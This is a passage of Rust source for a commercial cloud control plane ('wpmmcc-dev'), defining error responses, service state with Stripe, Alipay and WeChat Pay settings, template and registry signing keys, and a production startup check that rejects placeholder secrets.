//! Lightweight commercial cloud control plane for `wpmmcc-dev` (`DOC-04` / `DOC-08`).

pub mod admin;
pub mod auth;
pub mod billing;
pub mod collab;
pub mod orgs;
pub mod db;
pub mod payment_providers;
pub mod pg_store;
pub mod registry_dist;
pub mod security;
pub mod storage;
pub mod template_scan;
pub mod templates;

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration as StdDuration;

use axum::{
    Json, Router,
    extract::{DefaultBodyLimit, Query},
    http::StatusCode,
    middleware,
    response::{IntoResponse, Response},
    routing::{delete, get, post},
};
use base64::{Engine as _, engine::general_purpose::STANDARD as B64};
use ring::hmac;
use ring::rand::SystemRandom;
use ring::signature::{Ed25519KeyPair, KeyPair};
use thiserror::Error;

use crate::db::CloudDb;
use crate::payment_providers::{WechatCertStatus, WechatCertStore, WechatPlatformCertEntry};
use crate::pg_store::PgMirrorStore;
use crate::security::{
    CdnDownloadRateLimiter, CloudMetrics, InviteRedeemRateLimiter, PublishUploadRateLimiter,
    SecurityMiddlewareState, SharedRateLimiter, TemplateScanLimiter, build_cors_layer,
    default_cdn_download_limit_from_env, default_cors_origins_from_env,
    default_invite_redeem_limit_from_env, default_publish_upload_limit_from_env,
    default_rate_limit_from_env, default_trust_proxy_headers_from_env, prometheus_metrics,
    rate_limit_middleware,
};
use crate::storage::TemplateObjectStore;

#[derive(Debug, Error)]
pub enum CloudError {
    #[error("IO 错误: {0}")]
    Io(#[from] std::io::Error),
    #[error("JSON 错误: {0}")]
    Json(#[from] serde_json::Error),
    #[error("数据库错误: {0}")]
    Db(#[from] rusqlite::Error),
    #[error("请求参数错误: {0}")]
    BadRequest(String),
    #[error("模板上传超出大小限制：模板包上限为 64 MiB，JSON 请求另有编码后请求体上限")]
    TemplateUploadTooLarge,
    #[error("认证或权限校验失败: {0}")]
    Unauthorized(String),
    #[error("权限不足: {0}")]
    Forbidden(String),
    #[error("余额或流量配额不足: {0}")]
    PaymentRequired(String),
    #[error("超出商业配额或权限限制: {0}")]
    ForbiddenQuota(String),
    #[error("资源不存在: {0}")]
    NotFound(String),
    #[error("资源冲突: {0}")]
    Conflict(String),
    #[error("接口已下线: {0}")]
    DirectAddDeprecated(String),
    #[error("请求过于频繁: {0}")]
    TooManyRequests(String),
    #[error("上游网关错误: {0}")]
    BadGateway(String),
    #[error("服务暂不可用: {0}")]
    ServiceUnavailable(String),
    #[error("内部服务错误: {0}")]
    Internal(String),
}

impl IntoResponse for CloudError {
    fn into_response(self) -> Response {
        let (status, code) = match &self {
            Self::BadRequest(_) | Self::Json(_) => (StatusCode::BAD_REQUEST, "BAD_REQUEST"),
            Self::TemplateUploadTooLarge => (StatusCode::PAYLOAD_TOO_LARGE, "PAYLOAD_TOO_LARGE"),
            Self::Unauthorized(_) => (StatusCode::UNAUTHORIZED, "UNAUTHORIZED"),
            Self::Forbidden(_) => (StatusCode::FORBIDDEN, "FORBIDDEN"),
            Self::PaymentRequired(_) => (StatusCode::PAYMENT_REQUIRED, "PAYMENT_REQUIRED"),
            Self::ForbiddenQuota(_) => (StatusCode::FORBIDDEN, "QUOTA_EXCEEDED"),
            Self::NotFound(_) => (StatusCode::NOT_FOUND, "NOT_FOUND"),
            Self::Conflict(_) => (StatusCode::CONFLICT, "CONFLICT"),
            Self::DirectAddDeprecated(_) => (StatusCode::GONE, "DIRECT_ADD_DEPRECATED"),
            Self::TooManyRequests(_) => (StatusCode::TOO_MANY_REQUESTS, "RATE_LIMITED"),
            Self::BadGateway(_) => (StatusCode::BAD_GATEWAY, "BAD_GATEWAY"),
            Self::ServiceUnavailable(_) => {
                (StatusCode::SERVICE_UNAVAILABLE, "SERVICE_UNAVAILABLE")
            }
            Self::Io(_) | Self::Db(_) | Self::Internal(_) => {
                (StatusCode::INTERNAL_SERVER_ERROR, "INTERNAL_ERROR")
            }
        };
        let body = serde_json::json!({
            "ok": false,
            "code": code,
            "error": self.to_string()
        });
        (status, Json(body)).into_response()
    }
}

#[derive(Clone)]
pub struct CloudState {
    pub db: CloudDb,
    pub pg_store: Option<PgMirrorStore>,
    pub storage_dir: PathBuf,
    pub object_store: TemplateObjectStore,
    pub relay_signing_key: Arc<Ed25519KeyPair>,
    /// H05 / PUB-06: community template package envelope key — must stay distinct from relay
    /// tickets, Track-B registry signing (`WPMMCC_REGISTRY_SIGNING_*`), and the official
    /// template key (`WPMMCC_OFFICIAL_TEMPLATE_SIGNING_*`). REG-01: this key never signs or
    /// overrides custom Track-B registry assets.
    pub template_signing_key: Arc<Ed25519KeyPair>,
    /// True when community template key was loaded from `WPMMCC_TEMPLATE_SIGNING_*` (not auto-gen).
    pub template_signing_key_from_env: bool,
    /// H05 / PUB-05: independent official template package key (`is_official=true` only).
    pub official_template_signing_key: Arc<Ed25519KeyPair>,
    /// True when official template key was loaded from `WPMMCC_OFFICIAL_TEMPLATE_SIGNING_*`.
    pub official_template_signing_key_from_env: bool,
    pub registry_signing_key: Arc<Ed25519KeyPair>,
    /// True when Track-B key was loaded from `WPMMCC_REGISTRY_SIGNING_*` (not auto-gen).
    pub registry_signing_key_from_env: bool,
    pub registry_bundle_dir: Option<PathBuf>,
    pub registry_cache: Arc<std::sync::RwLock<registry_dist::RegistryBundleSnapshot>>,
    pub template_validation_public_keys: Arc<BTreeMap<String, Vec<u8>>>,
    pub billing_hmac_secret: String,
    pub grant_hmac_secret: String,
    pub internal_hmac_secret: String,
    pub cdn_hmac_secret: String,
    pub admin_secret: String,
    pub admin_totp_secret: Option<String>,
    pub cors_origins: Vec<String>,
    pub rate_limit_per_min: u32,
    /// H05 stub: in-memory per-user publish/upload window counter (before scan).
    pub publish_upload_limiter: Arc<PublishUploadRateLimiter>,
    /// H05 / PUB-04: in-memory per-user + per-IP invite redeem window counter.
    pub invite_redeem_limiter: Arc<InviteRedeemRateLimiter>,
    /// Dedicated local CDN download budget (per signed uid and per client IP).
    pub cdn_download_limiter: Arc<CdnDownloadRateLimiter>,
    /// PUB-02: global ≈ CPU/2 + per-user 1 concurrency for archive scans.
    pub template_scan_limiter: Arc<TemplateScanLimiter>,
    pub trust_proxy_headers: bool,
    pub stripe_secret_key: Option<String>,
    pub stripe_api_base: String,
    pub stripe_webhook_secret: Option<String>,
    pub alipay_gateway_url: Option<String>,
    pub alipay_app_id: String,
    pub alipay_private_key_pem: Option<String>,
    pub alipay_public_key_pem: Option<String>,
    pub alipay_notify_url: Option<String>,
    pub wechat_pay_api_base: Option<String>,
    pub wechat_mch_id: String,
    pub wechat_app_id: String,
    pub wechat_serial_no: String,
    pub wechat_api_v3_key: Option<String>,
    pub wechat_private_key_pem: Option<String>,
    pub wechat_platform_public_key_pem: Option<String>,
    pub wechat_platform_serial_no: Option<String>,
    pub wechat_platform_certs: BTreeMap<String, String>,
    pub wechat_platform_certs_path: Option<PathBuf>,
    pub wechat_cert_store: Arc<WechatCertStore>,
    pub wechat_notify_url: Option<String>,
    pub mail_api_url: Option<String>,
    pub mail_api_key: Option<String>,
    pub mail_from: String,
    pub email_retry_base_secs: u64,
    pub email_max_attempts: i32,
    pub http_client: reqwest::Client,
    pub expose_dev_tokens: bool,
    pub allow_mock_checkout_fallback: bool,
    pub reservation_reclaim_grace_secs: i64,
    pub metrics: Arc<CloudMetrics>,
}

fn load_template_validation_public_keys() -> Result<Arc<BTreeMap<String, Vec<u8>>>, CloudError> {
    let configured = env_first_nonempty(&["WPMMCC_TEMPLATE_VALIDATION_PUBLIC_KEYS_B64"]);
    #[cfg(test)]
    if configured.is_none() {
        return Ok(Arc::new(templates::test_validation_public_keys()));
    }
    let Some(raw) = configured else {
        return Ok(Arc::new(BTreeMap::new()));
    };
    let mut keys = BTreeMap::new();
    for encoded in raw.split(',').map(str::trim) {
        let key = B64.decode(encoded).map_err(|_| {
            CloudError::Internal("模板验证公钥配置不是有效 Base64".to_string())
        })?;
        if key.len() != 32 || keys.len() >= 16 {
            return Err(CloudError::Internal(
                "模板验证公钥必须为 Ed25519 32 字节，且最多配置 16 个".to_string(),
            ));
        }
        let key_id = crate::storage::sha256_hex(&key);
        if keys.insert(key_id, key).is_some() {
            return Err(CloudError::Internal(
                "模板验证公钥配置包含重复密钥".to_string(),
            ));
        }
    }
    Ok(Arc::new(keys))
}

fn env_first_nonempty(keys: &[&str]) -> Option<String> {
    for key in keys {
        if let Ok(v) = std::env::var(key) {
            let trimmed = v.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    None
}

impl CloudState {
    pub fn new(
        db: CloudDb,
        storage_dir: PathBuf,
        billing_hmac_secret: String,
        internal_hmac_secret: String,
        cdn_hmac_secret: String,
        admin_secret: String,
    ) -> Result<Self, CloudError> {
        let object_store = TemplateObjectStore::from_env_or_local(storage_dir.clone())?;
        Self::with_object_store(
            db,
            storage_dir,
            object_store,
            billing_hmac_secret,
            internal_hmac_secret,
            cdn_hmac_secret,
            admin_secret,
        )
    }

    pub fn with_object_store(
        db: CloudDb,
        storage_dir: PathBuf,
        object_store: TemplateObjectStore,
        billing_hmac_secret: String,
        internal_hmac_secret: String,
        cdn_hmac_secret: String,
        admin_secret: String,
    ) -> Result<Self, CloudError> {
        fs::create_dir_all(&storage_dir)?;
        let kp = load_or_create_relay_signing_key(&storage_dir)?;
        let (template_kp, template_signing_key_from_env) =
            load_or_create_template_signing_key(&storage_dir)?;
        let (official_template_kp, official_template_signing_key_from_env) =
            load_or_create_official_template_signing_key(&storage_dir)?;
        let (registry_kp, registry_signing_key_from_env) =
            registry_dist::load_or_create_registry_signing_key(&storage_dir)?;
        let registry_bundle_dir = registry_dist::resolve_registry_bundle_dir_from_env();
        let registry_cache =
            registry_dist::init_registry_cache(&registry_kp, registry_bundle_dir.as_deref())?;
        let template_validation_public_keys = load_template_validation_public_keys()?;
        let admin_totp_secret = env_first_nonempty(&["WPMMCC_ADMIN_TOTP_SECRET"]);
        let stripe_secret_key =
            env_first_nonempty(&["WPMMCC_STRIPE_SECRET_KEY", "STRIPE_SECRET_KEY"]);
        let stripe_api_base =
            env_first_nonempty(&["WPMMCC_STRIPE_API_BASE", "STRIPE_API_BASE"])
                .unwrap_or_else(|| "https://api.stripe.com".to_string());
        let stripe_webhook_secret =
            env_first_nonempty(&["WPMMCC_STRIPE_WEBHOOK_SECRET", "STRIPE_WEBHOOK_SECRET"]);
        let alipay_gateway_url =
            env_first_nonempty(&["WPMMCC_ALIPAY_GATEWAY_URL", "ALIPAY_GATEWAY_URL"]);
        let alipay_app_id = env_first_nonempty(&["WPMMCC_ALIPAY_APP_ID", "ALIPAY_APP_ID"])
            .unwrap_or_else(|| "2026000100000001".to_string());
        let alipay_private_key_pem = env_first_nonempty(&["WPMMCC_ALIPAY_PRIVATE_KEY_PEM"]);
        let alipay_public_key_pem = env_first_nonempty(&["WPMMCC_ALIPAY_PUBLIC_KEY_PEM"]);
        let alipay_notify_url = env_first_nonempty(&["WPMMCC_ALIPAY_NOTIFY_URL"]);
        let wechat_pay_api_base =
            env_first_nonempty(&["WPMMCC_WECHAT_API_BASE", "WECHAT_PAY_API_BASE"]);
        let wechat_mch_id = env_first_nonempty(&["WPMMCC_WECHAT_MCH_ID", "WECHAT_MCH_ID"])
            .unwrap_or_else(|| "1900000109".to_string());
        let wechat_app_id = env_first_nonempty(&["WPMMCC_WECHAT_APP_ID", "WECHAT_APP_ID"])
            .unwrap_or_else(|| "wx8888888888888888".to_string());
        let wechat_serial_no = env_first_nonempty(&["WPMMCC_WECHAT_SERIAL_NO"])
            .unwrap_or_else(|| "SERIAL_DEV_0001".to_string());
        let wechat_api_v3_key = env_first_nonempty(&["WPMMCC_WECHAT_API_V3_KEY"]);
        let wechat_private_key_pem = env_first_nonempty(&["WPMMCC_WECHAT_PRIVATE_KEY_PEM"]);
        let wechat_platform_public_key_pem =
            env_first_nonempty(&["WPMMCC_WECHAT_PLATFORM_PUBLIC_KEY_PEM"]);
        let wechat_platform_serial_no =
            env_first_nonempty(&["WPMMCC_WECHAT_PLATFORM_SERIAL_NO"]);
        let wechat_platform_certs_path =
            env_first_nonempty(&["WPMMCC_WECHAT_PLATFORM_CERTS_PATH"]).map(PathBuf::from);
        let wechat_cert_store = Arc::new(WechatCertStore::new());
        let mut wechat_platform_certs: BTreeMap<String, String> = BTreeMap::new();
        if let Some(ref path) = wechat_platform_certs_path
            && path.is_file()
        {
            let summaries = wechat_cert_store.reload_from_file(path)?;
            for s in summaries {
                if let Ok(Some(pem)) = wechat_cert_store
                    .resolve_pem_for_serial(&s.serial_no, chrono::Utc::now().timestamp())
                {
                    wechat_platform_certs.insert(s.serial_no, pem);
                }
            }
        } else if let Some(raw_json) = env_first_nonempty(&["WPMMCC_WECHAT_PLATFORM_CERTS_JSON"])
            && let Ok(entries) = WechatCertStore::parse_certs_json(&raw_json)
        {
            for e in &entries {
                if !e.serial_no.trim().is_empty() && !e.public_key_pem.trim().is_empty() {
                    wechat_platform_certs.insert(
                        e.serial_no.trim().to_string(),
                        e.public_key_pem.trim().to_string(),
                    );
                }
            }
            let _ = wechat_cert_store.replace_entries(entries);
        }
        let wechat_notify_url = env_first_nonempty(&["WPMMCC_WECHAT_NOTIFY_URL"]);
        let mail_api_url = env_first_nonempty(&["WPMMCC_MAIL_API_URL"]);
        let mail_api_key = env_first_nonempty(&["WPMMCC_MAIL_API_KEY"]);
        let mail_from = env_first_nonempty(&["WPMMCC_MAIL_FROM"])
            .unwrap_or_else(|| "noreply@wpmmcc.dev".to_string());
        let email_retry_base_secs = env_first_nonempty(&["WPMMCC_EMAIL_RETRY_BASE_SECS"])
            .and_then(|s| s.parse::<u64>().ok())
            .unwrap_or(5);
        let email_max_attempts = env_first_nonempty(&["WPMMCC_EMAIL_MAX_ATTEMPTS"])
            .and_then(|s| s.parse::<i32>().ok())
            .map(|n| n.max(1))
            .unwrap_or(5);
        let http_client = reqwest::Client::builder()
            .timeout(StdDuration::from_secs(10))
            .no_proxy()
            .build()
            .map_err(|e| CloudError::Internal(format!("构建云端 HTTP 客户端失败: {e}")))?;
        let expose_dev_tokens = std::env::var("WPMMCC_EXPOSE_DEV_TOKENS")
            .ok()
            .is_some_and(|s| matches!(s.trim(), "1" | "true" | "TRUE"));
        let allow_mock_checkout_fallback = std::env::var("WPMMCC_ALLOW_MOCK_CHECKOUT_FALLBACK")
            .ok()
            .is_some_and(|s| s.trim() == "1");
        let reservation_reclaim_grace_secs =
            env_first_nonempty(&["WPMMCC_RELAY_RESERVATION_GRACE_SECS"])
                .and_then(|s| s.parse::<i64>().ok())
                .filter(|&v| v >= 0)
                .unwrap_or(db::DEFAULT_RESERVATION_RECLAIM_GRACE_SECS);
        let grant_hmac_secret = env_first_nonempty(&["WPMMCC_GRANT_WEBHOOK_HMAC_SECRET"])
            .unwrap_or_else(|| db::DEFAULT_GRANT_WEBHOOK_HMAC_SECRET.to_string());

        admin::seed_sqlite_bootstrap_admin_from_env(&db)?;

        Ok(Self {
            db,
            pg_store: None,
            storage_dir,
            object_store,
            relay_signing_key: Arc::new(kp),
            template_signing_key: Arc::new(template_kp),
            template_signing_key_from_env,
            official_template_signing_key: Arc::new(official_template_kp),
            official_template_signing_key_from_env,
            registry_signing_key: Arc::new(registry_kp),
            registry_signing_key_from_env,
            registry_bundle_dir,
            registry_cache,
            template_validation_public_keys,
            billing_hmac_secret,
            grant_hmac_secret,
            internal_hmac_secret,
            cdn_hmac_secret,
            admin_secret,
            admin_totp_secret,
            cors_origins: default_cors_origins_from_env(),
            rate_limit_per_min: default_rate_limit_from_env(),
            publish_upload_limiter: Arc::new(PublishUploadRateLimiter::new(
                default_publish_upload_limit_from_env(),
            )),
            invite_redeem_limiter: Arc::new(InviteRedeemRateLimiter::new(
                default_invite_redeem_limit_from_env(),
            )),
            cdn_download_limiter: Arc::new(CdnDownloadRateLimiter::new(
                default_cdn_download_limit_from_env(),
            )),
            template_scan_limiter: Arc::new(TemplateScanLimiter::new()),
            trust_proxy_headers: default_trust_proxy_headers_from_env(),
            stripe_secret_key,
            stripe_api_base,
            stripe_webhook_secret,
            alipay_gateway_url,
            alipay_app_id,
            alipay_private_key_pem,
            alipay_public_key_pem,
            alipay_notify_url,
            wechat_pay_api_base,
            wechat_mch_id,
            wechat_app_id,
            wechat_serial_no,
            wechat_api_v3_key,
            wechat_private_key_pem,
            wechat_platform_public_key_pem,
            wechat_platform_serial_no,
            wechat_platform_certs,
            wechat_platform_certs_path,
            wechat_cert_store,
            wechat_notify_url,
            mail_api_url,
            mail_api_key,
            mail_from,
            email_retry_base_secs,
            email_max_attempts,
            http_client,
            expose_dev_tokens,
            allow_mock_checkout_fallback,
            reservation_reclaim_grace_secs,
            metrics: Arc::new(CloudMetrics::default()),
        })
    }

    pub fn with_reservation_reclaim_grace_secs(mut self, secs: i64) -> Self {
        self.reservation_reclaim_grace_secs = secs.max(0);
        self
    }

    pub fn with_grant_hmac_secret(mut self, secret: String) -> Self {
        self.grant_hmac_secret = secret;
        self
    }

    pub fn with_pg_store(mut self, pg: PgMirrorStore) -> Self {
        self.pg_store = Some(pg);
        self
    }

    pub fn with_admin_totp_secret(mut self, secret: Option<String>) -> Self {
        self.admin_totp_secret = secret.map(|s| s.trim().to_string()).filter(|s| !s.is_empty());
        self
    }

    pub fn with_cors_origins(mut self, origins: Vec<String>) -> Self {
        self.cors_origins = origins;
        self
    }

    pub fn with_rate_limit_per_min(mut self, limit_per_min: u32) -> Self {
        self.rate_limit_per_min = limit_per_min;
        self
    }

    pub fn with_publish_upload_limit_per_min(mut self, limit_per_min: u32) -> Self {
        self.publish_upload_limiter = Arc::new(PublishUploadRateLimiter::new(limit_per_min));
        self
    }

    pub fn with_invite_redeem_limit_per_min(mut self, limit_per_min: u32) -> Self {
        self.invite_redeem_limiter = Arc::new(InviteRedeemRateLimiter::new(limit_per_min));
        self
    }

    pub fn with_cdn_download_limit_per_min(mut self, limit_per_min: u32) -> Self {
        self.cdn_download_limiter = Arc::new(CdnDownloadRateLimiter::new(limit_per_min));
        self
    }

    pub fn with_trust_proxy_headers(mut self, trust: bool) -> Self {
        self.trust_proxy_headers = trust;
        self
    }

    pub fn with_stripe_config(
        mut self,
        secret_key: Option<String>,
        api_base: Option<String>,
    ) -> Self {
        self.stripe_secret_key = secret_key
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(base) = api_base.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.stripe_api_base = base;
        }
        self
    }

    pub fn with_stripe_webhook_secret(mut self, secret: Option<String>) -> Self {
        self.stripe_webhook_secret = secret
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self
    }

    pub fn with_alipay_config(
        mut self,
        gateway_url: Option<String>,
        app_id: Option<String>,
    ) -> Self {
        self.alipay_gateway_url = gateway_url
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(id) = app_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.alipay_app_id = id;
        }
        self
    }

    pub fn with_alipay_rsa2_config(
        mut self,
        gateway_url: Option<String>,
        app_id: Option<String>,
        private_key_pem: Option<String>,
        public_key_pem: Option<String>,
        notify_url: Option<String>,
    ) -> Self {
        self.alipay_gateway_url = gateway_url
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(id) = app_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.alipay_app_id = id;
        }
        self.alipay_private_key_pem = private_key_pem
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.alipay_public_key_pem = public_key_pem
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.alipay_notify_url = notify_url
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self
    }

    pub fn with_wechat_pay_config(
        mut self,
        api_base: Option<String>,
        mch_id: Option<String>,
        app_id: Option<String>,
    ) -> Self {
        self.wechat_pay_api_base = api_base
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(mch) = mch_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.wechat_mch_id = mch;
        }
        if let Some(app) = app_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.wechat_app_id = app;
        }
        self
    }

    #[allow(clippy::too_many_arguments)]
    pub fn with_wechat_pay_v3_config(
        mut self,
        api_base: Option<String>,
        mch_id: Option<String>,
        app_id: Option<String>,
        serial_no: Option<String>,
        api_v3_key: Option<String>,
        private_key_pem: Option<String>,
        platform_public_key_pem: Option<String>,
        notify_url: Option<String>,
    ) -> Self {
        self.wechat_pay_api_base = api_base
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(mch) = mch_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.wechat_mch_id = mch;
        }
        if let Some(app) = app_id.map(|s| s.trim().to_string()).filter(|s| !s.is_empty()) {
            self.wechat_app_id = app;
        }
        if let Some(sn) = serial_no
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
        {
            self.wechat_serial_no = sn;
        }
        self.wechat_api_v3_key = api_v3_key
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.wechat_private_key_pem = private_key_pem
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.wechat_platform_public_key_pem = platform_public_key_pem
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.wechat_notify_url = notify_url
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self
    }

    pub fn with_mail_api_config(
        mut self,
        api_url: Option<String>,
        api_key: Option<String>,
        mail_from: Option<String>,
    ) -> Self {
        self.mail_api_url = api_url
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self.mail_api_key = api_key
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        if let Some(from) = mail_from
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
        {
            self.mail_from = from;
        }
        self
    }

    pub fn with_wechat_platform_serial(mut self, serial_no: Option<String>) -> Self {
        self.wechat_platform_serial_no = serial_no
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        self
    }

    pub fn with_wechat_platform_certs(mut self, certs: BTreeMap<String, String>) -> Self {
        self.wechat_platform_certs = certs
            .into_iter()
            .map(|(k, v)| (k.trim().to_string(), v.trim().to_string()))
            .filter(|(k, v)| !k.is_empty() && !v.is_empty())
            .collect();
        let entries: Vec<WechatPlatformCertEntry> = self
            .wechat_platform_certs
            .iter()
            .map(|(serial_no, public_key_pem)| WechatPlatformCertEntry {
                serial_no: serial_no.clone(),
                public_key_pem: public_key_pem.clone(),
                status: WechatCertStatus::Active,
                effective_at: None,
                expires_at: None,
                grace_until: None,
            })
            .collect();
        let _ = self.wechat_cert_store.replace_entries(entries);
        self
    }

    pub fn with_wechat_cert_entries(self, entries: Vec<WechatPlatformCertEntry>) -> Self {
        let _ = self.wechat_cert_store.replace_entries(entries);
        self
    }

    pub fn with_wechat_platform_certs_path(mut self, path: Option<PathBuf>) -> Self {
        self.wechat_platform_certs_path = path;
        self
    }

    pub fn with_email_retry_base_secs(mut self, secs: u64) -> Self {
        self.email_retry_base_secs = secs;
        self
    }

    pub fn with_email_max_attempts(mut self, max_attempts: i32) -> Self {
        self.email_max_attempts = max_attempts.max(1);
        self
    }

    pub fn with_expose_dev_tokens(mut self, expose: bool) -> Self {
        self.expose_dev_tokens = expose;
        self
    }

    pub fn with_allow_mock_checkout_fallback(mut self, allow: bool) -> Self {
        self.allow_mock_checkout_fallback = allow;
        self
    }

    pub fn should_expose_dev_tokens(&self) -> bool {
        self.expose_dev_tokens
    }

    pub fn has_mail_delivery(&self) -> bool {
        self.mail_api_url
            .as_deref()
            .is_some_and(|u| !u.trim().is_empty())
    }

    pub fn relay_public_key_b64(&self) -> String {
        B64.encode(self.relay_signing_key.public_key().as_ref())
    }

    pub fn template_public_key_b64(&self) -> String {
        B64.encode(self.template_signing_key.public_key().as_ref())
    }

    pub fn official_template_public_key_b64(&self) -> String {
        B64.encode(self.official_template_signing_key.public_key().as_ref())
    }

    /// Acquire/CDN advertise the pubkey that signed this package (official vs community).
    pub fn package_signing_public_key_b64(&self, is_official: bool) -> String {
        if is_official {
            self.official_template_public_key_b64()
        } else {
            self.template_public_key_b64()
        }
    }

    pub fn registry_public_key_b64(&self) -> String {
        B64.encode(self.registry_signing_key.public_key().as_ref())
    }

    fn package_signing_key(&self, is_official: bool) -> &Ed25519KeyPair {
        if is_official {
            self.official_template_signing_key.as_ref()
        } else {
            self.template_signing_key.as_ref()
        }
    }

    pub fn with_registry_bundle_dir(mut self, dir: Option<PathBuf>) -> Result<Self, CloudError> {
        let fresh =
            registry_dist::build_registry_snapshot(&self.registry_signing_key, dir.as_deref())?;
        {
            let mut guard = self
                .registry_cache
                .write()
                .unwrap_or_else(|e| e.into_inner());
            *guard = fresh;
        }
        self.registry_bundle_dir = dir;
        Ok(self)
    }

    pub fn sign_template_package(
        &self,
        tpl_id: &str,
        version: &str,
        package_sha256: &str,
        is_official: bool,
    ) -> String {
        // H05 / PUB-05: envelope v2 covers is_official so clients fail-closed on unsigned flips.
        // compat: since 2026-12, keep v2 helper for already-signed packages / unit fixtures;
        // production acquire/CDN emit v2.1 via `sign_template_package_v2_1`.
        // Official packages use the independent official key; community keeps TEMPLATE key.
        let payload =
            cloud_tpl_canonical_message_v2(tpl_id, version, package_sha256, is_official);
        let sig = self.package_signing_key(is_official).sign(payload.as_bytes());
        B64.encode(sig.as_ref())
    }

    /// H05 / PUB-05: sign `wpmmcc-cloud-tpl-v2.1` covering `is_official` + `owner_id` +
    /// `visibility`. Production acquire/CDN emit this envelope and wire the claims for
    /// client verify; unsigned flips of those fields fail-closed.
    /// `is_official=true` → `WPMMCC_OFFICIAL_TEMPLATE_SIGNING_*`; otherwise TEMPLATE key.
    pub fn sign_template_package_v2_1(
        &self,
        tpl_id: &str,
        version: &str,
        package_sha256: &str,
        is_official: bool,
        owner_id: &str,
        visibility: &str,
    ) -> String {
        let payload = cloud_tpl_canonical_message_v2_1(
            tpl_id,
            version,
            package_sha256,
            is_official,
            owner_id,
            visibility,
        );
        let sig = self.package_signing_key(is_official).sign(payload.as_bytes());
        B64.encode(sig.as_ref())
    }

    pub fn validate_production_readiness(&self, listen_addr: &str) -> Result<(), String> {
        let env_mode = std::env::var("WPMMCC_ENV").ok();
        let allow_dev_defaults = std::env::var("WPMMCC_ALLOW_DEV_DEFAULTS")
            .ok()
            .is_some_and(|v| v.trim() == "1");
        self.validate_production_readiness_with_flags(
            listen_addr,
            env_mode.as_deref(),
            allow_dev_defaults,
        )
    }

    pub fn validate_production_readiness_with_flags(
        &self,
        listen_addr: &str,
        env_mode: Option<&str>,
        allow_dev_defaults: bool,
    ) -> Result<(), String> {
        let is_prod_env = env_mode.is_some_and(|v| {
            matches!(
                v.trim().to_ascii_lowercase().as_str(),
                "prod" | "production"
            )
        });
        let is_prod_mode =
            is_prod_env || (!is_loopback_listen_addr(listen_addr) && !allow_dev_defaults);
        if !is_prod_mode {
            return Ok(());
        }

        const FORBIDDEN_DEFAULTS: &[&str] = &[
            "dev-billing-hmac-secret",
            "dev-grant-webhook-hmac-secret",
            "dev-internal-hmac-secret",
            "dev-cdn-hmac-secret",
            "dev-admin-secret",
            "replace_me_in_env_prod",
        ];

        for (name, val) in [
            ("WPMMCC_BILLING_HMAC_SECRET", self.billing_hmac_secret.as_str()),
            (
                "WPMMCC_GRANT_WEBHOOK_HMAC_SECRET",
                self.grant_hmac_secret.as_str(),
            ),
            ("WPMMCC_INTERNAL_HMAC_SECRET", self.internal_hmac_secret.as_str()),
            ("WPMMCC_CDN_HMAC_SECRET", self.cdn_hmac_secret.as_str()),
            ("WPMMCC_ADMIN_SECRET", self.admin_secret.as_str()),
        ] {
            let trimmed = val.trim();
            if trimmed.is_empty()
                || trimmed.len() < 16
                || FORBIDDEN_DEFAULTS
                    .iter()
                    .any(|bad| trimmed.eq_ignore_ascii_case(bad))
                || trimmed.starts_with("REPLACE_WITH_")
            {
                return Err(format!(
                    "生产模式拒绝启动: 密钥 `{name}` 为空、长度不足 16 字符或仍为开发占位值"
                ));
            }
        }

        if self.grant_hmac_secret.trim() == self.billing_hmac_secret.trim() {
            return Err(
                "生产模式拒绝启动: WPMMCC_GRANT_WEBHOOK_HMAC_SECRET 必须独立配置，禁止复用 WPMMCC_BILLING_HMAC_SECRET"
                    .to_string(),
            );
        }

        if self.expose_dev_tokens {
            return Err("生产模式禁止开启 WPMMCC_EXPOSE_DEV_TOKENS".to_string());
        }
        if self.allow_mock_checkout_fallback {
            return Err("生产模式禁止开启 WPMMCC_ALLOW_MOCK_CHECKOUT_FALLBACK".to_string());
        }
        if self
            .stripe_secret_key
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty())
        {
            let valid_whsec = self.stripe_webhook_secret.as_deref().is_some_and(|s| {
                let trimmed = s.trim();
                !trimmed.is_empty() && !trimmed.starts_with("REPLACE_WITH_")
            });
            if !valid_whsec {
                return Err(
                    "生产模式拒绝启动: 已配置 STRIPE_SECRET_KEY 但缺少 STRIPE_WEBHOOK_SECRET，线上真实 Stripe 回调将全部验签失败"
                        .to_string(),
                );
            }
        }

        // H05 / PUB-05+06: community TEMPLATE, official TEMPLATE, and Track-B REGISTRY keys
        // must be explicit in production (never auto-gen / never shared with relay).
        if !self.template_signing_key_from_env {
            return Err(
                "生产模式拒绝启动: 缺少 WPMMCC_TEMPLATE_SIGNING_PKCS8_B64 或 WPMMCC_TEMPLATE_SIGNING_KEY_PATH（社区模板包签名密钥须与 relay 票据密钥分离）"
                    .to_string(),
            );
        }
